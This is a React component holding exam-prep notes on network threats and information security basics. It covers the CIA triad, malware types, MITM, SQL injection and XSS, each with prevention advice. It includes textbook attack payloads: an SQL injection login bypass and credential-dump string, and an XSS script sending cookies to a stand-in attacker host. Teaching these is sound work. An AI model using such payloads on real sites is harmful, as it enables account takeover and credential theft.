/**
 * src/pages/units/Unit1Content.jsx
 * Unit I — Network Threats, Attacks & Information Security Basics
 * Native JSX — no dangerouslySetInnerHTML
 */

import {
  SectionLabel,
  QuestionCard,
  Label,
  BodyText,
  Grid,
  Card,
  Step,
  Bullet,
  Hr,
  Mono,
  Note,
  Table,
  Flow,
} from "../../components/unit/UnitPrimitives.jsx";

export default function Unit1Content() {
  return (
    <div>
      <SectionLabel>Part A — Repeated questions (high priority)</SectionLabel>

      {/* Q1 */}
      <QuestionCard
        id="q1"
        badge="Q1"
        badgeVariant="rep"
        marks="2 marks"
        marksVariant="m2"
        title="Define: (i) Information Security (ii) Cyber Security. State objectives of Information Security."
      >
        <Label>Definitions</Label>
        <Grid cols={2}>
          <Card title="Information Security">
            Protection of information and information systems from unauthorized
            access, use, disclosure, disruption, modification, or destruction —
            ensuring Confidentiality, Integrity and Availability (CIA triad).
          </Card>
          <Card title="Cyber Security">
            The practice of protecting computer systems, networks, programs, and
            data from digital attacks, damage, or unauthorized access. A broader
            term that includes physical security of hardware as well.
          </Card>
        </Grid>
        <Label>Objectives of Information Security</Label>
        <Grid cols={3}>
          <Card title="Confidentiality">
            Ensures information is accessible only to those authorized to access
            it. Prevents unauthorized disclosure.
          </Card>
          <Card title="Integrity">
            Ensures accuracy and completeness of information. Prevents
            unauthorized modification.
          </Card>
          <Card title="Availability">
            Ensures authorized users have reliable and timely access to
            information when needed.
          </Card>
          <Card title="Authentication">
            Verifies the identity of users and systems before granting access.
          </Card>
          <Card title="Non-Repudiation">
            Prevents sender or receiver from denying a transmitted message.
            Provides proof of origin.
          </Card>
          <Card title="Accountability">
            Tracks actions of individuals to establish responsibility for their
            actions on a system.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q2 */}
      <QuestionCard
        id="q2"
        badge="Q2"
        badgeVariant="rep"
        marks="2 marks"
        marksVariant="m2"
        title="State any four types of passive attacks and active attacks."
      >
        <Grid cols={2}>
          <Card title="Passive Attacks (Eavesdropping)">
            Intercept and monitor without altering data.
            <br />
            <br />
            1. Release of message contents — reading confidential messages.
            <br />
            2. Traffic analysis — inferring info from patterns even if
            encrypted.
            <br />
            3. Eavesdropping — wiretapping to capture data in transit.
            <br />
            4. Footprinting — gathering info about target systems silently.
          </Card>
          <Card title="Active Attacks (Modification)">
            Alter data stream or create false streams.
            <br />
            <br />
            1. Masquerade — attacker impersonates another entity.
            <br />
            2. Replay — capturing and retransmitting valid data packets.
            <br />
            3. Modification of messages — altering transmitted data.
            <br />
            4. Denial of Service — overwhelming a resource to disrupt access.
          </Card>
        </Grid>
        <Note>
          Key difference: Passive attacks are hard to detect but easier to
          prevent. Active attacks are easier to detect but harder to prevent.
        </Note>
      </QuestionCard>

      {/* Q3 */}
      <QuestionCard
        id="q3"
        badge="Q3"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Explain the following types of malware: (i) Virus (ii) Worm (iii) Trojan Horse (iv) Spyware."
      >
        <Grid cols={2}>
          <Card title="Virus">
            A self-replicating malicious code that attaches itself to legitimate
            programs or files. Requires human action (opening a file) to spread.
            Can corrupt files, slow system, or steal data. Example: ILOVEYOU
            virus.
          </Card>
          <Card title="Worm">
            Self-replicating malware that spreads across networks without user
            interaction by exploiting system vulnerabilities. Does not need to
            attach to a host file. Can cause network congestion. Example:
            WannaCry worm.
          </Card>
          <Card title="Trojan Horse">
            Malicious program disguised as legitimate software. Does not
            replicate but creates a backdoor for attackers. Can give remote
            access, steal passwords, install other malware. Example: Remote
            Access Trojans (RATs).
          </Card>
          <Card title="Spyware">
            Software that secretly monitors user activities without consent.
            Collects keystrokes (keylogger), browsing history, passwords, and
            personal data. Sends collected data to attacker. Example:
            CoolWebSearch.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q4 */}
      <QuestionCard
        id="q4"
        badge="Q4"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Describe Phishing and Pharming attacks. How are they different?"
      >
        <Label>Phishing</Label>
        <BodyText>
          Phishing is a social engineering attack where an attacker sends
          fraudulent emails that appear to be from a legitimate organization
          (bank, company, etc.) to trick users into revealing sensitive
          information (passwords, credit card numbers) by clicking a malicious
          link that leads to a fake website.
        </BodyText>
        <Label>Pharming</Label>
        <BodyText>
          Pharming is a cyberattack that redirects users from a legitimate
          website to a fraudulent one without any user action — even if they
          type the correct URL. Achieved by poisoning DNS servers (DNS cache
          poisoning) or modifying the hosts file on the victim's computer.
        </BodyText>
        <Table
          headers={["Feature", "Phishing", "Pharming"]}
          rows={[
            [
              "Method",
              "Fraudulent emails / messages with malicious links",
              "DNS poisoning or hosts file modification",
            ],
            [
              "User action required",
              "Yes — user must click the link",
              "No — redirect happens automatically",
            ],
            [
              "Target",
              "Individual users (email-based)",
              "Large number of users (DNS-level)",
            ],
            ["Difficulty", "Easier to execute", "Technically more complex"],
            [
              "Prevention",
              "Email filtering, user awareness",
              "DNSSEC, anti-malware, certificate checking",
            ],
          ]}
        />
      </QuestionCard>

      {/* Q5 */}
      <QuestionCard
        id="q5"
        badge="Q5"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Explain SQL Injection attack. How can it be prevented?"
      >
        <Label>What is SQL Injection?</Label>
        <BodyText>
          SQL Injection (SQLi) is an attack where malicious SQL code is inserted
          into an input field to manipulate the backend database. The attacker
          exploits poor input validation to execute unauthorized SQL commands —
          reading, modifying, or deleting database data.
        </BodyText>
        <Label>How it works</Label>
        <Step n={1}>
          Attacker identifies a vulnerable input field (login form, search box).
        </Step>
        <Step n={2}>
          Enters malicious SQL: <strong>admin' OR '1'='1</strong> as username.
        </Step>
        <Step n={3}>
          The query becomes:{" "}
          <code>SELECT * FROM users WHERE username='admin' OR '1'='1'</code>
        </Step>
        <Step n={4}>
          Since '1'='1' is always true, the attacker logs in without a valid
          password.
        </Step>
        <Mono>{`Classic login bypass:
Username: admin' OR '1'='1
Password: anything
→ Returns all users → Login succeeds

Data dump:
' UNION SELECT username, password FROM users--
→ Dumps all credentials`}</Mono>
        <Label>Prevention</Label>
        <Grid cols={2}>
          <Card title="Prepared Statements">
            Use parameterized queries so user input is always treated as data,
            never as SQL code. Most effective defense.
          </Card>
          <Card title="Input Validation">
            Validate and sanitize all input. Reject unexpected characters like
            single quotes and double dashes.
          </Card>
          <Card title="Least Privilege">
            Database account used by the app should only have minimum required
            permissions (SELECT only if possible).
          </Card>
          <Card title="WAF">
            Deploy a Web Application Firewall to detect and block SQL injection
            patterns in HTTP requests.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q6 */}
      <QuestionCard
        id="q6"
        badge="Q6"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Explain Man-in-the-Middle (MITM) attack with a diagram."
      >
        <Label>Definition</Label>
        <BodyText>
          A Man-in-the-Middle (MITM) attack occurs when an attacker secretly
          intercepts and possibly alters communication between two parties who
          believe they are communicating directly with each other. The attacker
          positions themselves in between the sender and receiver.
        </BodyText>
        <Label>How MITM works</Label>
        <Step n={1}>Alice initiates communication intending to reach Bob.</Step>
        <Step n={2}>
          Mallory (attacker) intercepts Alice's request and establishes a
          separate connection with both Alice and Bob.
        </Step>
        <Step n={3}>
          Alice believes she is talking to Bob; Bob believes he is talking to
          Alice.
        </Step>
        <Step n={4}>
          Mallory can read, modify, or inject messages in both directions
          without either party knowing.
        </Step>
        <Flow
          steps={[
            { label: "Alice", bg: "rgba(16,185,129,0.1)" },
            { label: "↔ Mallory ↔", bg: "rgba(239,68,68,0.12)" },
            { label: "Bob", bg: "rgba(59,130,246,0.1)" },
          ]}
        />
        <Label>Common techniques</Label>
        <Grid cols={2}>
          <Card title="ARP Spoofing">
            Attacker sends fake ARP messages to associate their MAC address with
            a legitimate IP address on the LAN.
          </Card>
          <Card title="DNS Spoofing">
            Attacker poisons DNS cache to redirect domain lookups to
            attacker-controlled IP addresses.
          </Card>
          <Card title="SSL Stripping">
            Attacker downgrades HTTPS connections to HTTP so traffic can be read
            in plaintext.
          </Card>
          <Card title="Wi-Fi Eavesdropping">
            Attacker sets up a rogue Wi-Fi hotspot that victims connect to,
            routing all traffic through the attacker.
          </Card>
        </Grid>
        <Label>Prevention</Label>
        <Grid cols={2}>
          <Card title="Use HTTPS">
            HTTPS with valid certificates ensures encrypted communication that
            resists MITM.
          </Card>
          <Card title="Certificate Pinning">
            Apps validate server certificates against a known-good list,
            rejecting unexpected certificates.
          </Card>
          <Card title="VPN">
            Encrypts all traffic between the user and the VPN server, making
            interception useless.
          </Card>
          <Card title="MFA">
            Even if credentials are stolen via MITM, multi-factor authentication
            prevents account takeover.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q7 */}
      <QuestionCard
        id="q7"
        badge="Q7"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Describe the following threats: (i) Ransomware (ii) Rootkit (iii) Botnet (iv) Keylogger."
      >
        <Grid cols={2}>
          <Card title="Ransomware">
            Malware that encrypts victim's files and demands payment (ransom)
            for the decryption key. Often spreads through phishing emails or
            exploit kits. Example: WannaCry (2017) encrypted files on 200,000+
            computers worldwide. Prevention: regular backups, keep OS patched.
          </Card>
          <Card title="Rootkit">
            A stealthy malware that provides an attacker with persistent,
            privileged (root/admin) access while hiding its presence from OS and
            security tools. Can hide processes, files, and registry keys. Very
            difficult to detect and remove. Often requires OS reinstall.
          </Card>
          <Card title="Botnet">
            A network of compromised computers (bots/zombies) controlled by an
            attacker via a C&C (Command and Control) server. Used for DDoS
            attacks, spam, credential stuffing, and cryptocurrency mining
            without the owner's knowledge. Example: Mirai botnet (IoT devices).
          </Card>
          <Card title="Keylogger">
            Software (or hardware) that records keystrokes to capture passwords,
            credit card numbers, and private messages. Hardware keyloggers are
            physical devices plugged between keyboard and computer. Software
            keyloggers run silently as background processes.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q8 */}
      <QuestionCard
        id="q8"
        badge="Q8"
        badgeVariant="rep"
        marks="6 marks"
        marksVariant="m6"
        title="Explain OSI Security Architecture. Describe the three aspects: Security attacks, Security mechanisms, Security services."
      >
        <Label>OSI Security Architecture (X.800)</Label>
        <BodyText>
          The ITU-T X.800 OSI Security Architecture provides a systematic
          framework for network security. It organizes security into three core
          aspects: Security Attacks, Security Mechanisms, and Security Services.
        </BodyText>
        <Hr />
        <Label>1. Security Attacks — threats to security</Label>
        <Grid cols={2}>
          <Card title="Passive Attacks">
            Attacker monitors and reads data without modifying it. Hard to
            detect. Examples: eavesdropping, traffic analysis.
          </Card>
          <Card title="Active Attacks">
            Attacker modifies, fabricates, or disrupts data. Easier to detect,
            harder to prevent. Examples: DoS, replay, masquerade, modification.
          </Card>
        </Grid>
        <Hr />
        <Label>2. Security Mechanisms — tools to implement security</Label>
        <Grid cols={3}>
          <Card title="Encipherment">
            Transforming data to an unreadable form using encryption algorithms.
          </Card>
          <Card title="Digital Signature">
            Proof of authenticity attached to a message — verifies sender
            identity.
          </Card>
          <Card title="Access Control">
            Mechanisms to ensure only authorized entities access resources.
          </Card>
          <Card title="Data Integrity">
            Hash functions and checksums that detect unauthorized modification.
          </Card>
          <Card title="Authentication Exchange">
            Challenge-response protocols to verify identity (e.g., Kerberos).
          </Card>
          <Card title="Traffic Padding">
            Inserting dummy traffic to defeat traffic analysis attacks.
          </Card>
        </Grid>
        <Hr />
        <Label>3. Security Services — protection provided</Label>
        <Grid cols={3}>
          <Card title="Authentication">
            Assures that an entity is who it claims to be. Peer entity
            authentication and data origin authentication.
          </Card>
          <Card title="Access Control">
            Prevents unauthorized use of resources by enforcing policies.
          </Card>
          <Card title="Data Confidentiality">
            Ensures data is not disclosed to unauthorized parties (encryption).
          </Card>
          <Card title="Data Integrity">
            Ensures data has not been altered in transit.
          </Card>
          <Card title="Non-Repudiation">
            Prevents sender/receiver from denying their participation in a
            communication.
          </Card>
          <Card title="Availability">
            Ensures systems and services are accessible to authorized users when
            needed.
          </Card>
        </Grid>
      </QuestionCard>

      {/* Q9 */}
      <QuestionCard
        id="q9"
        badge="Q9"
        badgeVariant="rep"
        marks="4 marks"
        marksVariant="m4"
        title="Explain the following: (i) Spoofing (ii) Snooping (iii) Eavesdropping (iv) Port Scanning."
      >
        <Grid cols={2}>
          <Card title="Spoofing">
            Attacker disguises their identity by forging data. Types: IP
            spoofing (forging source IP), Email spoofing (forging sender email),
            ARP spoofing (forging MAC-IP binding). Used to bypass authentication
            or launch other attacks.
          </Card>
          <Card title="Snooping">
            Unauthorized access to another's private data. Can be performed on
            network traffic, emails, or files on a shared system. A general term
            encompassing many passive monitoring activities.
          </Card>
          <Card title="Eavesdropping">
            Secretly listening to private communications over a network without
            consent. Passive attack — data is intercepted but not modified. On
            Wi-Fi networks, any device in range can capture packets using tools
            like Wireshark.
          </Card>
          <Card title="Port Scanning">
            Technique to discover which ports on a host are open and what
            services are running. Used by attackers during reconnaissance.
            Tools: Nmap. An open port = potential attack entry point.
            Prevention: firewall rules to block unnecessary ports.
          </Card>
        </Grid>
      </QuestionCard>

      <SectionLabel>Part B — New K-Scheme questions</SectionLabel>

      {/* NQ1 */}
      <QuestionCard
        id="nq1"
        badge="NQ1"
        badgeVariant="new"
        marks="4 marks"
        marksVariant="m4"
        title="Explain the CIA Triad in detail. Give one real-world example for each component."
      >
        <BodyText>
          The CIA Triad is the foundational model of information security —
          three core principles that every security system should achieve.
        </BodyText>
        <Grid cols={3}>
          <Card title="Confidentiality">
            Ensures information is accessible only to those authorized to access
            it. Prevents unauthorized disclosure.
            <br />
            <br />
            <strong>Mechanisms:</strong> Encryption (AES, RSA), Access Control
            Lists, Data masking, VPNs.
            <br />
            <br />
            <strong>Example:</strong> WhatsApp end-to-end encryption ensures
            only sender and receiver can read messages — not even WhatsApp
            itself.
          </Card>
          <Card title="Integrity">
            Ensures information remains accurate, complete, and unmodified
            except through authorized processes.
            <br />
            <br />
            <strong>Mechanisms:</strong> Hash functions (SHA-256), Digital
            signatures, Checksums, Version control.
            <br />
            <br />
            <strong>Example:</strong> When downloading software, the SHA-256
            hash displayed on the website can be compared to the downloaded
            file's hash to confirm it hasn't been tampered with.
          </Card>
          <Card title="Availability">
            Ensures authorized users have reliable, timely access to information
            and resources when needed.
            <br />
            <br />
            <strong>Mechanisms:</strong> Redundancy, Load balancing, Disaster
            recovery, DDoS protection, RAID storage.
            <br />
            <br />
            <strong>Example:</strong> A hospital's patient management system
            must be available 24/7. A ransomware attack that takes it offline is
            an availability attack.
          </Card>
        </Grid>
        <Note>
          Beyond CIA: Modern security adds Authenticity (genuine source) and
          Non-repudiation (cannot deny action) as additional pillars.
        </Note>
      </QuestionCard>

      {/* NQ2 */}
      <QuestionCard
        id="nq2"
        badge="NQ2"
        badgeVariant="new"
        marks="4 marks"
        marksVariant="m4"
        title="Differentiate between Vulnerability, Threat, Risk, and Attack (with examples)."
      >
        <Table
          headers={["Term", "Definition", "Example"]}
          rows={[
            [
              "Vulnerability",
              "A weakness or flaw in a system that can be exploited.",
              "Unpatched OS, weak password policy, open port 23 (Telnet)",
            ],
            [
              "Threat",
              "A potential danger that might exploit a vulnerability to cause harm.",
              "A hacker who knows about the unpatched system and has the intent to exploit it",
            ],
            [
              "Risk",
              "The probability that a threat will exploit a vulnerability, resulting in loss. Risk = Threat × Vulnerability × Impact.",
              "If the unpatched server is internet-facing, the risk of exploitation is HIGH",
            ],
            [
              "Attack",
              "An actual attempt by a threat actor to exploit a vulnerability.",
              "The hacker runs an exploit script against the unpatched system and gains access",
            ],
          ]}
        />
        <Note>
          Security controls reduce risk by reducing vulnerabilities (patching)
          or reducing impact (backups). You cannot eliminate all risk — only
          manage it to an acceptable level.
        </Note>
      </QuestionCard>

      {/* NQ3 */}
      <QuestionCard
        id="nq3"
        badge="NQ3"
        badgeVariant="new"
        marks="4 marks"
        marksVariant="m4"
        title="Describe the following network attacks: (i) Replay Attack (ii) Session Hijacking (iii) Cross-Site Scripting (XSS)."
      >
        <Label>Replay Attack</Label>
        <BodyText>
          An attacker captures valid network data (e.g., an authentication
          token) and retransmits it later to gain unauthorized access —
          "replaying" the original legitimate communication. The attacker
          doesn't need to decrypt the data, just retransmit it.
        </BodyText>
        <BodyText>
          Prevention: Timestamps, Sequence numbers, Nonce (one-time random
          values) in messages.
        </BodyText>
        <Hr />
        <Label>Session Hijacking</Label>
        <BodyText>
          After a legitimate user authenticates, the server assigns a session ID
          (cookie). The attacker steals this session ID (via XSS, packet
          sniffing, or prediction) and uses it to impersonate the authenticated
          user without needing their password.
        </BodyText>
        <BodyText>
          Prevention: HTTPS for all communications, Secure and HttpOnly cookie
          flags, Session timeout, Regenerate session ID after login.
        </BodyText>
        <Hr />
        <Label>Cross-Site Scripting (XSS)</Label>
        <BodyText>
          Attacker injects malicious JavaScript into a web page that is then
          executed in other users' browsers. Used to steal cookies, redirect
          users, or deface websites. Types: Stored XSS (persisted in database),
          Reflected XSS (in URL), DOM-based XSS.
        </BodyText>
        <Mono>{`Malicious input:
<script>document.location='http://attacker.com/steal?cookie='+document.cookie</script>

When victim visits the page, their browser sends their session cookie to the attacker.`}</Mono>
        <BodyText>
          Prevention: Output encoding, Content Security Policy (CSP), Input
          validation, HTMLspecialchars().
        </BodyText>
      </QuestionCard>
    </div>
  );
}
